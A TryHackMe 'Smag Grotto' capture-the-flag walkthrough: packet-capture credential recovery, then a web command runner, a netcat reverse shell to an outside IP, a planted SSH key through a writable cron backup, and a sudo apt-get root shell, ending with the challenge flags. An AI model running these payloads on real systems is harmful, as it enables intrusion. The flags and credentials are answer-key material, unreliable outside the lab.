# TryHackMe — Smag Grotto

> A webmail viewer leaks an internal network-migration email thread and a disguised packet capture. The capture holds plaintext credentials to a hidden virtual host whose admin panel is a built-in command runner. From there, a writable cron-managed SSH key backup grants a foothold as a real user, and a `sudo` misconfiguration on `apt-get` finishes the job.

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation%20%7c%20PCAP%20Analysis-orange?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)

---

## 🗺️ Attack Path Summary

```
Nmap scan (22, 80)
        │
        ▼
Gobuster → /mail/ webmail viewer → internal email thread + pcap attachment
        │
        ▼
wget via hidden Base64-named folder → clean pcap
        │
        ▼
Wireshark Follow TCP Stream → plaintext creds for development.smag.thm
        │
        ▼
/etc/hosts entry → admin.php login panel → built-in command runner
        │
        ▼
Reverse shell payload → shell as www-data
        │
        ▼
/etc/crontab → root job copies writable backup file into jake's authorized_keys
        │
        ▼
Overwrite jake_id_rsa.pub.backup with our own public key
        │
        ▼
ssh -i <our key> jake@target → USER FLAG
        │
        ▼
sudo -l → apt-get allowed as root (NOPASSWD)
        │
        ▼
sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh → ROOT FLAG
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC 10.48.129.141
```

<img width="821" height="321" alt="1" src="https://github.com/user-attachments/assets/6c0a4981-f00f-487e-ae90-42b6d3cb3a3b" />

**Results:**
 
|  Port  | Service |                    Version                     |
|--------|---------|------------------------------------------------|
| 22/tcp |   ssh   |        OpenSSH 7.2p2 Ubuntu 4ubuntu2.8         |
| 80/tcp |   http  | Apache httpd 2.4.18 (Ubuntu) — title: *"Smag"* |

---

## 2. Web Enumeration

```bash
gobuster dir -u http://10.48.129.141 -w /usr/share/wordlists/dirb/common.txt
```

<img width="718" height="415" alt="2" src="https://github.com/user-attachments/assets/391ec14e-5280-4680-a6d2-97f050c644b3" />

Found `/mail/` alongside the expected `index.php` and some forbidden paths (`.htaccess`, `.htpasswd`, `/server-status`).

### The main site

<img width="781" height="319" alt="3" src="https://github.com/user-attachments/assets/a6efccef-9564-4755-a69d-5043e019b1e7" />

Just a placeholder "under development" page — the real content is elsewhere.

### `/mail/` — a webmail viewer

<img width="995" height="642" alt="4" src="https://github.com/user-attachments/assets/b51f36c9-6cbe-4b3c-b84f-4c0d39cdc6b9" />

An internal email thread about a **network migration** is visible:


Two useful details: an attached **packet capture**, and a reply noting the file is **corrupted when downloaded normally** — the page itself notes *"all attachments must be downloaded with wget"*.

---

## 3. Retrieving the Capture

Downloading the linked file directly reproduces the "anomaly" the reply mentions. Instead, fetching it through a path-traversal-style link with a Base64-named hidden folder (`aW1wb3J0YW50` → `important`) retrieves a clean copy:

```bash
wget http://10.48.185.244/mail/../aW1wb3J0YW50/dHJhY2Uy.pcap
```

<img width="726" height="201" alt="5" src="https://github.com/user-attachments/assets/3bf99c88-bc91-4b42-9c7e-839418a03e06" />

---

## 4. Analyzing the Packet Capture

Opened the capture in Wireshark and followed the TCP stream:

<img width="773" height="448" alt="6" src="https://github.com/user-attachments/assets/2a7801d7-3f23-4a83-8c0d-018605d8c68b" />

```http
POST /login.php HTTP/1.1
Host: development.smag.thm
...
username=helpdesk&password=cH4nG3M3_n0w
```

🔑 **Credentials found:** `helpdesk : cH4nG3M3_n0w`, for a virtual host: `development.smag.thm`.

---

## 5. Reaching the Hidden Virtual Host

Added the hostname to `/etc/hosts`:

<img width="443" height="147" alt="7" src="https://github.com/user-attachments/assets/9f26da68-d3e6-4258-99b1-aa1140945fc5" />

### Directory listing

<img width="680" height="325" alt="8" src="https://github.com/user-attachments/assets/62580d6a-3211-42c7-8e34-a7bf2c8099ca" />

```
admin.php
login.php
materialize.min.css
```

### Logging in

<img width="869" height="558" alt="9" src="https://github.com/user-attachments/assets/5334cee0-8df3-4882-b84b-8ae78bcd127e" />

Logged in with the credentials recovered from the packet capture.

---

## 6. Command Execution via the Admin Panel

The admin panel is a built-in **"Enter a command"** runner:

<img width="849" height="509" alt="10-1" src="https://github.com/user-attachments/assets/6013f9a0-4bdb-4ab3-8997-5423ddb69fca" />

### Reverse shell payload

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 192.168.137.77 1234 >/tmp/f
```

<img width="845" height="441" alt="10-2" src="https://github.com/user-attachments/assets/025c67c2-2fb9-4c17-8010-bc442a254cb6" />

### Catching the shell

<img width="536" height="137" alt="10-3" src="https://github.com/user-attachments/assets/e3516699-e427-47a5-863b-0cd643568743" />

---

## 7. Finding the Privilege Escalation Path — Writable Cron Backup

```bash
cat /etc/crontab
```

<img width="872" height="263" alt="11" src="https://github.com/user-attachments/assets/509bdec3-137c-42a4-8088-04b92194caa4" />

A custom entry stands out, running **every minute as root**:

```
* * * * * root /bin/cat /opt/.backups/jake_id_rsa.pub.backup > /home/jake/.ssh/authorized_keys
```

This job blindly copies the contents of a backup file into user `jake`'s `authorized_keys` — if that backup file is writable, we control what key can SSH in as `jake`.

### Checking the file's permissions

<img width="547" height="196" alt="11-2" src="https://github.com/user-attachments/assets/cbdf6a41-a16f-48b4-ac35-73473f426d3c" />

```
-rw-rw-rw- 1 root root 563 Jun 5 2020 jake_id_rsa.pub.backup
```

Confirmed: **world-writable** — a direct path to planting our own public key.

---

## 8. Planting an SSH Key

### Generating a new key pair locally

```bash
ssh-keygen
```

<img width="625" height="361" alt="12" src="https://github.com/user-attachments/assets/273857f8-02c7-4046-b5b0-ec4612cc01d6" />

```bash
cat ~/.ssh/id_ed25519.pub
```

<img width="846" height="132" alt="12-2" src="https://github.com/user-attachments/assets/f7c0e97b-87a3-457d-ad2b-48f9edd622e1" />

### Overwriting the backup file (via the www-data shell)

<img width="1052" height="65" alt="12-3" src="https://github.com/user-attachments/assets/e0cd921b-5465-4622-83d6-462198b40a25" />

Within the next minute, the root cron job copies this file's content into `/home/jake/.ssh/authorized_keys`.

---

## 9. SSH Access as `jake`

```bash
ssh -i id_ed25519 jake@10.48.182.231
```

<img width="753" height="295" alt="13" src="https://github.com/user-attachments/assets/4490c9a9-37de-4dbe-8375-34cdaf0d3496" />

Foothold achieved as `jake`.

---

## 10. Capturing the User Flag

<img width="303" height="84" alt="14" src="https://github.com/user-attachments/assets/95103089-aa54-4240-9d09-2b7a696ac19a" />

🚩 **User flag:** `iusGorV7EbmxM5AuIe2w499msaSuqU3j`

---

## 11. Privilege Escalation — `sudo`/GTFOBins (`apt-get`)

```bash
sudo -l
```

<img width="978" height="109" alt="15" src="https://github.com/user-attachments/assets/f6e53822-f2ee-4637-a73f-610345c7e830" />

`apt-get` is a well-documented [GTFOBins](https://gtfobins.github.io/gtfobins/apt-get/) privilege escalation vector: its update hooks can be abused to spawn an arbitrary shell as root.

```bash
sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
```

<img width="617" height="68" alt="16" src="https://github.com/user-attachments/assets/14f91a2c-b787-4af8-90f2-a18cc8d2bb51" />

Root access achieved.

---

## 12. Capturing the Root Flag

<img width="331" height="100" alt="17" src="https://github.com/user-attachments/assets/fbc266b9-96fb-4d37-a677-1b695e22491c" />

🚩 **Root flag:** `uJr6zRgetaniyHVRqqL58uRasybBKz2T`

---

